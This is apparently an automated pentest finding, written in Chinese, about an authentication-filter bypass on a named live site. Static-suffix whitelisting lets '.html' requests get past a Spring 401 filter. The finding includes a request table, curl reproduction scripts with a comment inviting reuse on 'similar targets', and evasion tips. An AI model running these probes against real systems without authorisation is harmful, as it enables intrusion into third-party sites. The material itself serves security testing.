# nanac.memenana.com 401 鉴权过滤器：*.html 静态后缀白名单绕过（静态资源面）

## 结论
- 机制成立：全站 401 过滤器按静态资源后缀白名单放行，`.html` 请求不被拦截，直接进入 Spring MVC/静态资源层。
- 实际产出有限：只能取到 classpath 静态文件（`/swagger-ui.html` 200，springfox Swagger UI 壳 3318B）；所有动态端点的 `.html` 变体均 404。
- 定级 low（未泄露业务数据/配置明细）。

## 对照链（同一时间窗 3.5s 间隔，均经平台代理，无凭据）
| 请求 | 结果 | 说明 |
|---|---|---|
| GET /zzzq9x7.txt | 401, len=845 | 自定义 401 页，引用 ../static/401.png，带 Spring CORS `vary` 头 |
| GET /zzzq9x7.html | 404, len=845 | 404 页引用 ../static/404.png，同样带 Spring `vary` 头 ⇒ 已穿过过滤器进 MVC |
| GET /zzzq9x7.do | 401, body md5 = cc9ff8277347eeec92946b6a639129d5（与 /zzzq9x7 一致） | 401 来自过滤器，不是路由 |
| GET /actuator/health | 401, len=845 | 受保护端点基线 |
| GET /swagger-ui.html | 200, text/html, 3318B, last-modified Tue, 28 Jul 2026 09:53:36 GMT, cf-cache-status: DYNAMIC | 正文 `<title>Swagger UI</title>` + "HTML for static distribution bundle build" |

## 阴性边界（实测）
/actuator/health.html、/actuator/env.html、/v3/api-docs.html、/v2/api-docs.html、/userCoin/update.html、/userBalance/all.html → 全部 404（845B）。
结论：该站 Spring MVC suffix pattern matching 关闭，`.html` 只能在静态资源层落地，不能读 actuator 明细或业务 JSON。

## 复现命令
```bash
T=https://nanac.memenana.com   # 换成同类目标
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'
C="curl -sk --noproxy '*' --http1.1 --path-as-is -A $UA"

$C -o /dev/null -w 'txt   %{http_code} %{size_download}\n' "$T/zzzq9x7.txt"
$C -o /dev/null -w 'html  %{http_code} %{size_download}\n' "$T/zzzq9x7.html"
$C -o /dev/null -w 'do    %{http_code} %{size_download}\n' "$T/zzzq9x7.do"
$C -o /dev/null -w 'act   %{http_code} %{size_download}\n' "$T/actuator/health"

# 取静态产出
$C -D hdr.txt -o body.html -w 'swag  %{http_code} %{size_download}\n' "$T/swagger-ui.html"
head -n 20 hdr.txt; grep -o '<title>[^<]*</title>' body.html

# 边界
for p in /actuator/health.html /actuator/env.html /v3/api-docs.html /v2/api-docs.html \
         /userCoin/update.html /userBalance/all.html; do
  $C -o /dev/null -w "$p  %{http_code} %{size_download}\n" "$T$p"
done
```

## 判定要点
1. **401 → 404 才是穿透证据**。若 `.html` 变体仍 401，说明白名单不含 html 或过滤器按前缀匹配。
2. 用 **404 页静态资源名**（如 ../static/404.png）与 Spring `vary` 头区分「后端 404」与「边缘/代理 404」。
3. 用 `.do`/无后缀版的 body md5 相等，证明 401 来源是过滤器。
4. 命中 200 时要看 `content-type` 与正文：SPA fallback 返回的 index.html 不算穿透。

## 常见假阴性原因
- 走本地 HTTP 代理 → 代理页/证书错误（必须 `--noproxy '*'` 或显式出口）。
- 未加 `--path-as-is`，路径被归一化。
- HTTP/2 被 CDN/WAF 回 505/空体 → `--http1.1`。
- 目标白名单是「目录前缀」而非「后缀」——换目录变体再测。

## 来源
finding#699 / task#222，产物目录 /opt/artex/data/tasks/222/i39144（r_*.bin / a_*.bin / s_*.bin / b_*.bin 与 .hdr）。